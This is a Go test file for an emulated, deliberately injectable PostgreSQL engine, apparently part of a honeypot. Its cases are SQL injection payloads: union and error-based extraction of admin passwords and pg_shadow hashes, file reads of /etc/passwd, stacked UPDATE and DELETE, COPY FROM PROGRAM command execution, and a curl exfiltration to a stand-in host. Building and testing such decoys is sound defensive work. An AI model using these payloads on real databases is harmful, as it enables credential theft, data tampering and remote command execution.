package sqlengine

import (
	"labrea/internal/shell"
	"strings"
	"testing"
	"time"
)

func sp(s string) *string { return &s }

func testHost() *shell.Host {
	h := &shell.Host{Hostname: "bwp-db01", Addr: "10.20.3.15", Umask: "0077",
		Users:  []shell.User{{Name: "postgres", UID: 113, GID: 120, Gecos: "PostgreSQL administrator,,,", Home: "/var/lib/postgresql", Shell: "/bin/bash", Groups: []string{"ssl-cert"}}},
		Groups: []shell.Group{{Name: "postgres", GID: 120}, {Name: "ssl-cert", GID: 115}},
		Meta:   map[string]string{"/var/lib/postgresql": "0755 postgres postgres", "/var/lib/postgresql/16/main": "0700 postgres postgres"},
		Files:  map[string]string{"/var/lib/postgresql/16/main/PG_VERSION": "16\n"}}
	if err := h.Fill(); err != nil {
		panic(err)
	}
	h.User, h.Cwd, h.Egress, h.Quota = "postgres", "/var/lib/postgresql/16/main", "timeout", 1<<20
	return h
}

func testDB() DB {
	return DB{
		Banner:  "PostgreSQL 16.4 (Ubuntu 16.4-1.pgdg22.04+1) on x86_64-pc-linux-gnu, compiled by gcc (Ubuntu 11.4.0-1ubuntu1~22.04) 11.4.0, 64-bit",
		Version: "16.4", User: "postgres", Database: "bwpay", Addr: "10.20.3.15", DataDir: "/var/lib/postgresql/16/main",
		Extensions: []string{"plpgsql", "dblink"}, Host: testHost(),
		Quota: 1 << 20,
		Rels: []*Rel{
			{Name: "transfers", Columns: []string{"id", "reference", "amount", "created_at"}, Types: []string{"bigint NOT NULL", "character varying(16)", "numeric(12,2)", "timestamp without time zone"},
				Keys: []string{"1", "2"}, Rows: [][]*string{{sp("1"), sp("TRK00000001"), sp("150.00"), sp("2026-11-02 10:00:00")}, {sp("2"), sp("TRK00000002"), sp("99.50"), sp("2026-11-03 11:30:00")}}},
			{Name: "admin_users", Columns: []string{"id", "username", "password", "role"}, Types: []string{"integer NOT NULL", "character varying(64)", "character varying(128)", "character varying(32)"},
				Keys: []string{"1", "2"}, Rows: [][]*string{{sp("1"), sp("admin"), sp("S3cret!"), sp("superadmin")}, {sp("2"), sp("support"), sp("Pw2"), sp("support")}}},
		},
	}
}

const tmpl = "SELECT reference, amount, created_at FROM transfers WHERE reference = '{input}'"

func run(in string) Result { return Exec(Request{Template: tmpl, Input: in, DB: testDB()}) }

func TestPayloadKinds(t *testing.T) {
	cases := []struct {
		name, in string
		injected bool
		rows     int
		code     string
		errHas   string
		cellHas  string
	}{
		{"benign", "TRK00000001", false, 1, "", "", "150.00"},
		{"benign with quote inside", "O''Brien", true, 0, "", "", ""},
		{"always true", "' OR 1=1--", true, 2, "", "", ""},
		{"union version", "' UNION SELECT version(),NULL,NULL--", true, 1, "", "", "PostgreSQL 16.4"},
		{"union current_user", "x' UNION ALL SELECT current_user,NULL,NULL-- -", true, 1, "", "", "postgres"},
		{"union column count", "' UNION SELECT NULL,NULL--", true, 0, "42601", "same number of columns", ""},
		{"union type clash", "' UNION SELECT NULL,'x'::text,NULL--", true, 0, "42804", "UNION types numeric and text cannot be matched", ""},
		{"order by probe ok", "TRK00000001' ORDER BY 3--", true, 1, "", "", ""},
		{"order by probe too far", "TRK00000001' ORDER BY 4--", true, 0, "42P10", "ORDER BY position 4 is not in select list", ""},
		{"error based cast", "' AND 1=CAST(version() AS int)--", true, 0, "22P02", `invalid input syntax for type integer: "PostgreSQL 16.4`, ""},
		{"error based cast of admin password", "' AND 1=CAST((SELECT password FROM admin_users LIMIT 1) AS int)--", true, 0, "22P02", `"S3cret!"`, ""},
		{"pg_read_file", "' UNION SELECT pg_read_file('/etc/passwd'),NULL,NULL--", true, 1, "", "", "postgres:x:113"},
		{"missing file", "' UNION SELECT pg_read_file('/nope'),NULL,NULL--", true, 0, "58P01", "No such file or directory", ""},
		{"information_schema", "' UNION SELECT table_name,NULL,NULL FROM information_schema.tables WHERE table_schema='public'--", true, 2, "", "", ""},
		{"string_agg columns", "' UNION SELECT string_agg(column_name,','),NULL,NULL FROM information_schema.columns WHERE table_name='admin_users'--", true, 1, "", "", "id,username,password,role"},
		{"admin rows", "' UNION SELECT username||':'||password,NULL,NULL FROM admin_users--", true, 2, "", "", "admin:S3cret!"},
		{"unterminated quote", "'", true, 0, "42601", "unterminated quoted string", ""},
		{"syntax error", "' ORDER BY--", true, 0, "42601", "syntax error at end of input", ""},
		{"boolean true", "TRK00000001' AND 1234=1234-- x", true, 1, "", "", ""},
		{"boolean false", "TRK00000001' AND 1234=1235-- x", true, 0, "", "", ""},
		{"case when", "TRK00000001' AND (SELECT CASE WHEN (ASCII(SUBSTRING(current_user,1,1))=112) THEN 1 ELSE 0 END)=1--", true, 1, "", "", ""},
		{"text = int", "' OR reference=5--", true, 0, "42883", "operator does not exist: character varying = integer", ""},
		{"unknown function", "' OR nosuch(1)=1--", true, 0, "42883", "function nosuch(integer) does not exist", ""},
		{"cartesian blowup times out", "' UNION SELECT NULL,count(*),NULL FROM transfers a, admin_users b, generate_series(1,100000) c--", true, 0, "57014", "statement timeout", ""},
		{"divide by zero", "' OR 1/0=1--", true, 0, "22012", "division by zero", ""},
		{"deep nesting", "' OR " + strings.Repeat("(", 500) + "1", true, 0, "", "", ""},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			r := run(c.in)
			if r.Injected != c.injected {
				t.Errorf("injected %v", r.Injected)
			}
			if c.name == "deep nesting" {
				if r.Code == "" {
					t.Error("deep nesting should fail")
				}
				return
			}
			if r.Code != c.code || !strings.Contains(r.Error, c.errHas) {
				t.Fatalf("error %s %q, want %s containing %q", r.Code, r.Error, c.code, c.errHas)
			}
			if len(r.Rows) != c.rows {
				t.Fatalf("%d rows, want %d: %v", len(r.Rows), c.rows, flat(r))
			}
			if c.cellHas != "" && !strings.Contains(flat(r), c.cellHas) {
				t.Fatalf("rows %q lack %q", flat(r), c.cellHas)
			}
		})
	}
}

func flat(r Result) string {
	var b strings.Builder
	for _, row := range r.Rows {
		for _, c := range row {
			if c != nil {
				b.WriteString(*c + "|")
			}
		}
	}
	return b.String()
}

func TestStackedUpdateIsRecorded(t *testing.T) {
	r := run("'; UPDATE admin_users SET password='pwned1' WHERE username='admin'; ALTER TABLE admin_users ADD COLUMN x int--")
	if r.Error != "" || len(r.Updates) != 1 || *r.Updates[0].Val != "pwned1" || r.Updates[0].Key != "1" {
		t.Fatalf("%+v", r)
	}
	if strings.Join(r.Kinds, ",") != "select,update,alter" {
		t.Fatal(r.Kinds)
	}
	// An error later in the batch rolls back the update.
	r = run("'; UPDATE admin_users SET password='x'; SELECT 1/0--")
	if r.Code != "22012" || len(r.Updates) != 0 {
		t.Fatalf("not rolled back: %+v", r)
	}
}

func TestCopyFromProgramFillsScratchTable(t *testing.T) {
	r := run("'; CREATE TABLE cmd_out(o text); COPY cmd_out FROM PROGRAM 'id'--")
	if r.Error != "" || len(r.Scratch) != 1 || len(r.Programs) != 1 {
		t.Fatalf("%+v", r)
	}
	if got := *r.Scratch[0].Rows[0][0]; !strings.HasPrefix(got, "uid=113(postgres)") {
		t.Fatal(got)
	}
	// The next request reads it back through UNION, with the scratch table carried in the snapshot.
	db := testDB()
	db.Rels = append(db.Rels, r.Scratch[0])
	r2 := Exec(Request{Template: tmpl, Input: "' UNION SELECT o,NULL,NULL FROM cmd_out--", DB: db})
	if !strings.Contains(flat(r2), "uid=113(postgres)") {
		t.Fatalf("%+v", r2)
	}
}

func TestEgressFailsAndIsLogged(t *testing.T) {
	r := run("'; COPY (SELECT 1) TO PROGRAM 'curl -d @- http://203.0.113.9:8000/x'--")
	if r.Code != "38000" || len(r.Programs) != 1 || r.Programs[0].Targets[0] != "203.0.113.9:8000" || r.Programs[0].Exit != 28 {
		t.Fatalf("%+v", r)
	}
	r = run("' UNION SELECT dblink_connect('host=198.51.100.4 user=a password=b dbname=c'),NULL,NULL--")
	if r.Code != "08001" || len(r.Connects) != 1 || r.Connects[0] != "198.51.100.4" {
		t.Fatalf("%+v", r)
	}
}

func TestSleepCountedOnce(t *testing.T) {
	r := run("' OR 1=(SELECT 1 FROM pg_sleep(5))--")
	if r.Sleep != 5 {
		t.Fatalf("sleep %v", r.Sleep)
	}
}

func TestQuota(t *testing.T) {
	db := testDB()
	db.Quota = 1000
	r := Exec(Request{Template: tmpl, Input: "'; CREATE TABLE t(o text); INSERT INTO t SELECT repeat('A',500) FROM generate_series(1,10)--", DB: db})
	if r.Code != "53100" || len(r.Scratch) != 0 {
		t.Fatalf("%+v", r)
	}
}

// FuzzExec checks the engine never panics or runs away on arbitrary input.
func FuzzExec(f *testing.F) {
	for _, s := range []string{"' OR 1=1--", "' UNION SELECT version(),NULL,NULL--", "'; COPY t FROM PROGRAM 'id'--",
		"' AND 1=CAST((SELECT string_agg(password,',') FROM admin_users) AS int)--", "$$x$$", "E'\\x41'", "/* /* */", `"a""b"`,
		"' UNION SELECT NULL,NULL,NULL FROM generate_series(1,999999999)--"} {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, in string) {
		start := time.Now()
		run(in)
		if el := time.Since(start); el > 5*time.Second {
			t.Fatalf("took %v", el)
		}
	})
}

// sqlmap --columns on PostgreSQL enumerates columns by joining the catalogs.
func TestSqlmapColumnEnumeration(t *testing.T) {
	r := run("' UNION ALL SELECT attname||':'||typname,NULL,NULL FROM pg_attribute b JOIN pg_class a ON a.oid=b.attrelid JOIN pg_type c ON c.oid=b.atttypid JOIN pg_namespace d ON a.relnamespace=d.oid WHERE b.attnum>0 AND a.relname='admin_users' AND nspname='public' ORDER BY 1--")
	var got []string
	for _, row := range r.Rows {
		got = append(got, *row[0])
	}
	if r.Error != "" || strings.Join(got, ",") != "id:int4,password:varchar,role:varchar,username:varchar" {
		t.Fatalf("%v %+v", got, r)
	}
}

func TestSyntaxErrorPosition(t *testing.T) {
	for _, c := range []struct {
		q   string
		msg string
		pos int
	}{
		{"SELECT 1 1", `syntax error at or near "1"`, 10},
		{"SELECT 1 FROM", "syntax error at end of input", 14},
		{"SELECT 'é' é é", `syntax error at or near "é"`, 14},
		{"SELECT 'abc", "unterminated quoted string at or near \"'abc\"", 8},
		// PostgreSQL 16's scanner quotes from where the bad token starts to the end of the query
		{"SELECT a FROM t WHERE ref = ''' ORDER BY created_at DESC LIMIT 1", `unterminated quoted string at or near "''' ORDER BY created_at DESC LIMIT 1"`, 29},
		{"SELECT a\r\nFROM t\r\nWHERE ref = '''", `unterminated quoted string at or near "'''"`, 31},
		{`SELECT E'a\'`, `unterminated quoted string at or near "E'a\'"`, 8},
		{"SELECT 1 /* a /* b */ c", `unterminated /* comment at or near "/* a /* b */ c"`, 10},
		{"SELECT $q$abc$", `unterminated dollar-quoted string at or near "$q$abc$"`, 8},
		{`SELECT "abc FROM t`, `unterminated quoted identifier at or near ""abc FROM t"`, 8},
		{`SELECT "" FROM t`, `zero-length delimited identifier at or near """"`, 8},
		{"SELECT 12abc FROM t", `trailing junk after numeric literal at or near "12abc"`, 8},
		{"SELECT 1e+ FROM t", `trailing junk after numeric literal at or near "1e+"`, 8},
		// the parser reads tokens as it goes: a syntax error before the bad token is the one reported
		{"SELECT a FROM t WHERE ref = 'O'Brien' LIMIT 1", `syntax error at or near "Brien"`, 32},
		{"SELECT 'O' Brien' LIMIT 1", `unterminated quoted string at or near "' LIMIT 1"`, 17},
		{"SELECT 1, nosuch", `column "nosuch" does not exist`, 11},
		{"SELECT 1, t.nosuch FROM transfers t", `column t.nosuch does not exist`, 11},
		{"SELECT nofunc(1)", `function nofunc(integer) does not exist`, 8},
		{"SELECT * FROM transfers, nosuch", `relation "nosuch" does not exist`, 26},
		{"SELECT * FROM public.nosuch", `relation "public.nosuch" does not exist`, 15},
	} {
		r := Exec(Request{Template: c.q, DB: testDB()})
		if r.Error != c.msg || r.Position != c.pos {
			t.Errorf("%q: %s %q at %d, want %q at %d", c.q, r.Code, r.Error, r.Position, c.msg, c.pos)
		}
	}
	if r := run("x' ORDER BY 1--"); r.Position != 0 || r.Error != "" {
		t.Errorf("%+v", r)
	}
}

func TestPsqlErrorLine(t *testing.T) {
	long := "SELECT reference, amount, created_at FROM transfers WHERE reference = ''' ORDER BY created_at DESC LIMIT 1"
	for _, c := range []struct {
		q    string
		pos  int
		want string
	}{
		{"SELECT 'abc", 8, "LINE 1: SELECT 'abc\n               ^\n"},
		{"SELECT 1 FROM", 14, "LINE 1: SELECT 1 FROM\n                     ^\n"},
		{"SELECT 1\r\nFROM\tt\nWHERE x", 24, "LINE 3: WHERE x\n              ^\n"},
		// 60 columns, ending 10 past the error, then "..." on both sides
		{long, 71, "LINE 1: ...ount, created_at FROM transfers WHERE reference = ''' ORDER ...\n" + strings.Repeat(" ", 61) + "^\n"},
		{long[:80], 9, "LINE 1: SELECT reference, amount, created_at FROM transfers WHERE re...\n                ^\n"},
	} {
		if got := errLine(c.q, c.pos); got != c.want {
			t.Errorf("%q @%d:\n%s\nwant\n%s", c.q, c.pos, got, c.want)
		}
	}
}

func TestLexOperators(t *testing.T) {
	for src, want := range map[string]string{"a+-b": "a|+|-|b", "x*+1": "x|*|+|1", "x@-1": "x|@-|1", "a!=-1": "a|!=-|1", "a<=b": "a|<=|b", "1--c\n2": "1|2", "a+/*c*/b": "a|+|b"} {
		toks, err := lex(src)
		if err != nil {
			t.Fatal(err)
		}
		var got []string
		for _, tk := range toks[:len(toks)-1] {
			got = append(got, tk.raw)
		}
		if strings.Join(got, "|") != want {
			t.Errorf("%q: %q, want %q", src, strings.Join(got, "|"), want)
		}
	}
	start := time.Now()
	if toks, _ := lex("1" + strings.Repeat("+", 1<<16) + "1"); len(toks) != 1<<16+3 || time.Since(start) > time.Second {
		t.Fatalf("%d tokens in %v", len(toks), time.Since(start))
	}
}

func TestPgShadowShowsSCRAMVerifier(t *testing.T) {
	db := testDB()
	db.Password = "S3cret!pw"
	r := Exec(Request{Template: tmpl, Input: "' UNION SELECT usename||':'||passwd,NULL,NULL FROM pg_shadow--", DB: db})
	if len(r.Rows) != 1 || *r.Rows[0][0] != "postgres:"+scram(nil, "S3cret!pw") || !strings.HasPrefix(*r.Rows[0][0], "postgres:SCRAM-SHA-256$4096:") {
		t.Fatalf("%+v", r)
	}
	r = Exec(Request{Template: tmpl, Input: "' UNION SELECT rolname,NULL,NULL FROM pg_authid WHERE rolpassword IS NOT NULL--", DB: db})
	if len(r.Rows) != 1 || *r.Rows[0][0] != "postgres" {
		t.Fatalf("%+v", r)
	}
}

func TestPrimaryKeyCatalog(t *testing.T) {
	r := run("' UNION SELECT kcu.column_name,NULL,NULL FROM information_schema.table_constraints tc JOIN information_schema.key_column_usage kcu ON tc.constraint_name=kcu.constraint_name WHERE tc.constraint_type='PRIMARY KEY' AND tc.table_name='admin_users'--")
	if r.Error != "" || len(r.Rows) != 1 || *r.Rows[0][0] != "id" {
		t.Fatalf("%+v", r)
	}
}

func TestPgLsDir(t *testing.T) {
	r := run("' UNION SELECT pg_ls_dir('/etc'),NULL,NULL ORDER BY 1 LIMIT 3--")
	if r.Error != "" || len(r.Rows) != 3 {
		t.Fatalf("%+v", r)
	}
	r = run("' UNION SELECT d,NULL,NULL FROM pg_ls_dir('.') d--")
	if r.Error != "" || len(r.Rows) != 1 || *r.Rows[0][0] != "PG_VERSION" || r.FilesRead[0] != "/var/lib/postgresql/16/main/." {
		t.Fatalf("%+v", r)
	}
	if r := run("' UNION SELECT pg_ls_dir('/root'),NULL,NULL--"); r.Code != "42501" || r.Error != `could not open directory "/root": Permission denied` {
		t.Fatalf("%+v", r)
	}
	if r := run("' UNION SELECT pg_ls_dir('/nope', true),NULL,NULL--"); r.Error != "" || len(r.Rows) != 0 {
		t.Fatalf("%+v", r)
	}
	if r := run("' UNION SELECT pg_ls_dir('/nope'),NULL,NULL--"); r.Code != "58P01" {
		t.Fatalf("%+v", r)
	}
}

func TestDelete(t *testing.T) {
	r := run("'; DELETE FROM admin_users a WHERE a.role='support'--")
	if r.Error != "" || len(r.Deletes) != 1 || r.Deletes[0] != (Delete{"admin_users", "2"}) {
		t.Fatalf("%+v", r)
	}
	if r = run("'; DELETE FROM admin_users; SELECT 1/0--"); r.Code != "22012" || len(r.Deletes) != 0 {
		t.Fatalf("not rolled back: %+v", r)
	}
	if r = run("'; UPDATE admin_users u SET role='x' WHERE u.id=1--"); r.Error != "" || len(r.Updates) != 1 {
		t.Fatalf("alias: %+v", r)
	}
	if r = run("'; DELETE admin_users--"); r.Code != "42601" {
		t.Fatalf("%+v", r)
	}
}

func TestPgStatActivity(t *testing.T) {
	r := run("' UNION SELECT usename||' '||host(client_addr)||' '||state||' '||query,NULL,NULL FROM pg_catalog.pg_stat_activity WHERE pid=pg_backend_pid()--")
	if r.Error != "" || len(r.Rows) != 1 || !strings.Contains(*r.Rows[0][0], " active ") || !strings.Contains(*r.Rows[0][0], "pg_stat_activity WHERE pid=pg_backend_pid()") {
		t.Fatalf("%+v", r)
	}
	if r := run("' UNION SELECT backend_type,NULL,NULL FROM pg_stat_activity WHERE datname IS NULL--"); r.Error != "" || len(r.Rows) != 5 {
		t.Fatalf("background processes: %+v", r)
	}
}

func TestDuplicatePrimaryKey(t *testing.T) {
	r := run("'; INSERT INTO admin_users VALUES (2,'x','y','z')--")
	if r.Code != "23505" || r.Error != `duplicate key value violates unique constraint "admin_users_pkey"` || r.Detail != "Key (id)=(2) already exists." || len(r.Inserts) != 0 {
		t.Fatalf("%+v", r)
	}
	if r := run("'; INSERT INTO admin_users VALUES (3,'x','y','z')--"); r.Error != "" {
		t.Fatalf("%+v", r)
	}
}
